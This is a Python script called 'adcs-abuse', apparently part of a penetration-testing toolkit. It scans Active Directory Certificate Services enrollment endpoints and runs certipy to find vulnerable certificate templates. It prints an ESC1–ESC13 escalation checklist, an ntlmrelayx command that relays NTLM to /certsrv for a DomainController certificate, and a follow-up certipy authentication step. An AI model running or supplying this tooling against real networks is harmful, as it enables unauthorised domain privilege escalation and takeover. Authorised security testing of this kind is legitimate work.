#!/usr/bin/env python3
"""adcs-abuse - certificate services exposure and ESC checks.

Probes the HTTP enrollment endpoints every CA exposes, runs certipy when it is
installed, and prints the ESC checklist with the exact request for each template
condition. No certificate is requested here; that is a separate, authorised step.
"""
import argparse
import os
import re
import shutil
import subprocess
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

ESC = {
    "ESC1": "template mengizinkan requester menentukan SAN -> minta cert sebagai admin",
    "ESC2": "template Any Purpose -> bisa dipakai untuk client auth",
    "ESC3": "enrollment agent -> minta cert on behalf of user lain",
    "ESC4": "ACL template writable -> ubah jadi ESC1",
    "ESC6": "EDITF_ATTRIBUTESUBJECTALTNAME2 aktif -> SAN bebas di semua template",
    "ESC7": "ManageCA/ManageCertificates -> approve request sendiri",
    "ESC8": "HTTP enrollment tanpa EPA -> NTLM relay ke /certsrv",
    "ESC9": "no security extension -> perubahan UPN tidak dicek",
    "ESC11": "ICP RPC tanpa signing -> relay ke RPC",
    "ESC13": "issuance policy group link -> cert memberi akses group",
}

ENDPOINTS = ["/certsrv/", "/certsrv/certfnsh.asp", "/certsrv/default.asp",
             "/CertSrv/", "/ADPolicyProvider/", "/certsrv/mscep/",
             "/certsrv/mscep_admin/"]


def probe(host, timeout):
    base = host if host.startswith("http") else "http://" + host
    found = []
    for p in ENDPOINTS:
        r = net.get(base.rstrip("/") + p, timeout=timeout)
        if r.status in (200, 401, 403, 405):
            log.ok(f"{r.status:<4} {p}  server={r.h('server')[:30]}")
            found.append((p, r.status, r.h("server")))
        elif r.status == 404:
            continue
    return found


def certipy(domain, user, password, dc, timeout):
    for exe in ("certipy", "certipy-ad"):
        path = shutil.which(exe)
        if not path:
            continue
        cmd = [path, "find", "-u", f"{user}@{domain}", "-p", password, "-dc-ip", dc,
               "-vulnerable", "-stdout"]
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
            return (r.stdout + r.stderr)[:4000]
        except Exception as e:
            return f"error: {e}"
    return None


def run(a):
    log.banner(f"adcs {a.host}")
    found = probe(a.host, a.timeout)
    if not found:
        log.warn("nol endpoint enrollment (port 80 tertutup / path beda)")
    else:
        log.ok(f"{len(found)} endpoint CA terjangkau")
        if any(p.startswith("/certsrv") for p, _, _ in found):
            log.ok("Web enrollment aktif -> cek ESC8 (relay NTLM ke /certsrv)")
            log.raw("    sudo impacket-ntlmrelayx -t http://%s/certsrv/certfnsh.asp "
                    "-smb2support --adcs --template DomainController" % a.host)

    if a.domain and a.user:
        log.info("certipy find")
        out = certipy(a.domain, a.user, a.password, a.dc or a.host, a.timeout * 6)
        if out:
            for line in out.splitlines()[:40]:
                log.raw("  " + line)
        else:
            log.warn("certipy tidak terpasang; jalankan di box yang punya impacket")

    print()
    log.ok("checklist ESC")
    for k, v in ESC.items():
        log.raw(f"  {k:<6} {v}")

    log.info("setelah dapat cert: certipy auth -pfx user.pfx -dc-ip " + (a.dc or a.host))
    if a.evidence and found:
        log.save(a.evidence, "adcs.txt",
                 "\n".join("\t".join(map(str, f)) for f in found))
    return 0


def add_args(p):
    p.add_argument("--host", required=True, help="ca.corp.local atau http://ip")
    p.add_argument("--domain", default="")
    p.add_argument("--user", default="")
    p.add_argument("--password", default="")
    p.add_argument("--dc", default="")
    p.add_argument("--timeout", type=float, default=10)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="adcs_abuse", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
